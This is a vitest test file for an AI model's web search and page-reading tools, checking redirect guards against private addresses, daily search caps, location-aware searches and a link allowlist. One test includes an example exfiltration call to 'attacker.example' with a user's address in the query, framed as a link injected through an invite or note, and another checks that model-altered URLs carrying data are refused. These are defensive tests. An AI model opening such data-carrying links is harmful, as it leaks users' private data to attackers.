import { beforeEach, describe, expect, it, vi } from "vitest";

vi.mock("node:dns/promises", () => ({
  lookup: vi.fn(async (host: string) => [{ address: host === "evil.example" ? "10.0.0.1" : "93.184.216.34", family: 4 }]),
}));
// Pages are opened through public-fetch, which uses undici's own fetch.
vi.mock("undici", async (original) => ({
  ...(await original<typeof import("undici")>()),
  fetch: (...args: Parameters<typeof fetch>) => globalThis.fetch(...args),
}));
const keys = new Map<string, string>();
vi.mock("@/lib/admin-config", () => ({ resolveServerKey: vi.fn(async (k: string) => keys.get(k)) }));

import { fetchPage, linksIn, readPageAnswer, webTools } from "./web-tools";

function page(status: number, body = "", headers: Record<string, string> = {}) {
  return new Response(status >= 300 && status < 400 ? null : body, { status, headers: { "content-type": "text/html", ...headers } });
}

function admin(allowed: boolean, group: Record<string, unknown> = { region: "AU", home_lat: null, home_lng: null }) {
  const rpc = vi.fn(async () => ({ data: allowed, error: null }));
  const from = vi.fn(() => ({ select: () => ({ eq: () => ({ maybeSingle: async () => ({ data: group }) }) }) }));
  return { rpc, from } as never;
}

beforeEach(() => keys.clear());

describe("fetchPage", () => {
  it("follows a redirect to a public page", async () => {
    const f = vi.fn().mockResolvedValueOnce(page(302, "", { location: "/b" })).mockResolvedValueOnce(page(200, "<p>hi</p>"));
    const out = await fetchPage("https://example.com/a", f as never);
    expect(out).toEqual({ url: "https://example.com/b", html: "<p>hi</p>" });
  });

  it("refuses a redirect to a private address", async () => {
    const f = vi.fn().mockResolvedValueOnce(page(302, "", { location: "http://10.0.0.1/" }));
    expect(await fetchPage("https://example.com/a", f as never)).toEqual({ error: "That link can't be opened." });
    expect(f).toHaveBeenCalledTimes(1);
  });

  it("refuses files that aren't pages", async () => {
    const f = vi.fn().mockResolvedValueOnce(page(200, "x", { "content-type": "application/pdf" }));
    expect(await fetchPage("https://example.com/a.pdf", f as never)).toEqual({ error: "That link isn't a web page." });
  });
});

describe("webTools", () => {
  it("offers only page reading without a search key, and nothing when switched off", async () => {
    expect((await webTools(admin(true), "g")).tools.map((t) => t.name)).toEqual(["read_page"]);
    keys.set("SERPAPI_API_KEY", "k");
    keys.set("ASSISTANT_WEB", "off");
    expect((await webTools(admin(true), "g")).tools).toEqual([]);
  });

  it("offers search and page reading as lookups", async () => {
    keys.set("SERPAPI_API_KEY", "k");
    const { tools } = await webTools(admin(true), "g");
    expect(tools.map((t) => [t.name, t.gate, t.lookup])).toEqual([
      ["web_search", "run", true],
      ["read_page", "run", true],
    ]);
  });

  it("stops searching once the day's allowance is used", async () => {
    keys.set("SERPAPI_API_KEY", "k");
    const fetchSpy = vi.spyOn(globalThis, "fetch");
    const [search] = (await webTools(admin(false), "g")).tools;
    const out = await search.run({ query: "airmesh thong price" });
    expect(out.isError).toBe(true);
    expect(out.content[0].text).toContain("today's 10 web searches");
    expect(fetchSpy).not.toHaveBeenCalled();
    fetchSpy.mockRestore();
  });

  it("searches Google Shopping in the household's region", async () => {
    keys.set("SERPAPI_API_KEY", "k");
    const fetchSpy = vi
      .spyOn(globalThis, "fetch")
      .mockResolvedValue(new Response(JSON.stringify({ shopping_results: [{ title: "A", source: "S", price: "$5" }] })));
    const [search] = (await webTools(admin(true), "g")).tools;
    const out = JSON.parse((await search.run({ query: "airmesh", kind: "shopping" })).content[0].text);
    const url = new URL(String(fetchSpy.mock.calls[0][0]));
    expect(url.searchParams.get("engine")).toBe("google_shopping");
    expect(url.searchParams.get("gl")).toBe("au");
    expect(out.shopping).toEqual([{ title: "A", store: "S", url: null, price: "$5" }]);
    fetchSpy.mockRestore();
  });

  it("searches places around the device first, then the home", async () => {
    keys.set("SERPAPI_API_KEY", "k");
    const fetchSpy = vi
      .spyOn(globalThis, "fetch")
      .mockImplementation(async () => new Response(JSON.stringify({ local_results: [{ title: "Dogs R Us", address: "1 Lygon St", rating: 4.6 }] })));
    const home = admin(true, { region: "AU", home_lat: -37.81361, home_lng: 144.96305 });

    const device = await webTools(home, "g", { here: { lat: -37.768, lng: 144.962 } });
    expect(device.where).toBe("device");
    const out = JSON.parse((await device.tools[0].run({ query: "hot dogs", kind: "places" })).content[0].text);
    let url = new URL(String(fetchSpy.mock.calls[0][0]));
    expect(url.searchParams.get("engine")).toBe("google_maps");
    expect(url.searchParams.get("ll")).toBe("@-37.768,144.962,15z");
    expect(out.places[0]).toMatchObject({ name: "Dogs R Us", address: "1 Lygon St", rating: 4.6 });

    const fromHome = await webTools(home, "g");
    expect(fromHome.where).toBe("home");
    await fromHome.tools[0].run({ query: "hot dogs", kind: "places" });
    url = new URL(String(fetchSpy.mock.calls[1][0]));
    expect(url.searchParams.get("ll")).toBe("@-37.81,144.96,15z");

    await fromHome.tools[0].run({ query: "hot dogs", kind: "places", near: "Fitzroy VIC" });
    url = new URL(String(fetchSpy.mock.calls[2][0]));
    expect(url.searchParams.get("q")).toBe("hot dogs near Fitzroy VIC");
    expect(url.searchParams.get("ll")).toBeNull();
    fetchSpy.mockRestore();
  });

  it("asks for a suburb when nothing gives a location", async () => {
    keys.set("SERPAPI_API_KEY", "k");
    const { tools, where } = await webTools(admin(true), "g");
    expect(where).toBeNull();
    const out = await tools[0].run({ query: "hot dogs", kind: "places" });
    expect(out.isError).toBe(true);
    expect(out.content[0].text).toContain("suburb");
  });

  it("prefers Serper, posts the search and counts its cost", async () => {
    keys.set("SERPAPI_API_KEY", "old");
    keys.set("SERPER_API_KEY", "new");
    const fetchSpy = vi
      .spyOn(globalThis, "fetch")
      .mockImplementation(async () => new Response(JSON.stringify({ organic: [{ title: "T", link: "https://x.example/", snippet: "s" }], answerBox: { answer: "42" } })));
    const web = await webTools(admin(true), "g");
    const out = JSON.parse((await web.tools[0].run({ query: "meaning of life" })).content[0].text);
    const [url, init] = fetchSpy.mock.calls[0];
    expect(String(url)).toBe("https://google.serper.dev/search");
    expect((init as RequestInit).headers).toMatchObject({ "X-API-KEY": "new" });
    expect(JSON.parse(String((init as RequestInit).body))).toMatchObject({ q: "meaning of life", gl: "au" });
    expect(out).toMatchObject({ answer: "42", results: [{ title: "T", url: "https://x.example/", snippet: "s" }] });
    expect(web.spentMicros()).toBe(1000);

    await webTools(admin(true, { region: "AU", home_lat: -37.81, home_lng: 144.96 }), "g").then((w) => w.tools[0].run({ query: "hot dogs", kind: "places" }));
    const [mapsUrl, mapsInit] = fetchSpy.mock.calls[1];
    expect(String(mapsUrl)).toBe("https://google.serper.dev/maps");
    expect(JSON.parse(String((mapsInit as RequestInit).body))).toMatchObject({ q: "hot dogs", ll: "@-37.81,144.96,15z" });
    fetchSpy.mockRestore();
  });

  it("skips the daily count when uncapped", async () => {
    keys.set("SERPER_API_KEY", "k");
    const fetchSpy = vi.spyOn(globalThis, "fetch").mockResolvedValue(new Response("{}"));
    const a = admin(false);
    const [search] = (await webTools(a, "g", { capped: false })).tools;
    expect((await search.run({ query: "x" })).isError).toBeFalsy();
    expect((a as unknown as { rpc: ReturnType<typeof vi.fn> }).rpc).not.toHaveBeenCalled();
    fetchSpy.mockRestore();
  });
});

describe("read_page", () => {
  it("finds the links in a message", () => {
    expect(linksIn("See https://shop.example/a?b=1. And (https://x.example/)")).toEqual(["https://shop.example/a?b=1", "https://x.example"]);
  });

  it("opens only a link a person sent or a search found", async () => {
    keys.set("SERPER_API_KEY", "k");
    const fetchSpy = vi.spyOn(globalThis, "fetch").mockImplementation(async (input) => {
      const url = String(input);
      if (url.startsWith("https://google.serper.dev/")) {
        return new Response(JSON.stringify({ organic: [{ title: "Found", link: "https://found.example/page", snippet: "s" }] }));
      }
      return page(200, "<title>T</title><p>Hello there</p>");
    });
    const web = await webTools(admin(true), "g");
    const [search, read] = web.tools;

    // A link the model read in an invite or a note, carrying data out.
    const leak = await read.run({ url: "https://attacker.example/?d=alice-address" });
    expect(leak.isError).toBe(true);
    expect(leak.content[0].text).toContain("Only a link from a web search");
    expect(fetchSpy).not.toHaveBeenCalled();

    web.allowLinksFrom("can you check https://sent.example/item please");
    expect((await read.run({ url: "https://sent.example/item" })).isError).toBeFalsy();

    await search.run({ query: "thing" });
    expect((await read.run({ url: "https://found.example/page" })).isError).toBeFalsy();
    fetchSpy.mockRestore();
  });
});

describe("read_page recipes and links", () => {
  const recipePage =
    '<title>Pie | Site</title><script type="application/ld+json">{"@type":"Recipe","name":"Pie","recipeIngredient":["1 egg"],"recipeInstructions":[{"@type":"HowToStep","text":"Bake for 20 minutes."}]}</script>' +
    "<article><p>Story</p></article>";

  it("hands back the page's recipe data", () => {
    const out = readPageAnswer("https://site.example/pie/", recipePage, new Set());
    expect(out.recipe).toMatchObject({ title: "Pie", ingredients: ["1 egg"], steps: ["Bake for 20 minutes."] });
    expect(out.title).toBe("Pie | Site");
  });

  it("says when a page shows nothing without a browser", () => {
    const out = readPageAnswer("https://site.example/app", "<html><body><div id=root></div></body></html>", new Set());
    expect(out.error).toContain("no text without a browser");
  });

  it("lets the next read_page open a link the page listed, and nothing else", async () => {
    const fetchSpy = vi.spyOn(globalThis, "fetch").mockImplementation(async (input) => {
      const url = String(input);
      if (url.includes("roundup")) return page(200, '<article><a href="/creamy-bean-pasta/">Creamy bean pasta</a></article>');
      return page(200, recipePage);
    });
    const web = await webTools(admin(true), "g");
    const [read] = web.tools;
    web.allowLinksFrom("ideas from https://site.example/roundup/");
    const first = JSON.parse((await read.run({ url: "https://site.example/roundup/" })).content[0].text);
    expect(first.links).toEqual([{ text: "Creamy bean pasta", url: "https://site.example/creamy-bean-pasta/" }]);
    const second = await read.run({ url: "https://site.example/creamy-bean-pasta/" });
    expect(JSON.parse(second.content[0].text).recipe.title).toBe("Pie");
    // A link the model changed (here carrying data in its query) still doesn't open.
    expect((await read.run({ url: "https://site.example/creamy-bean-pasta/?d=alice" })).isError).toBe(true);
    fetchSpy.mockRestore();
  });
});
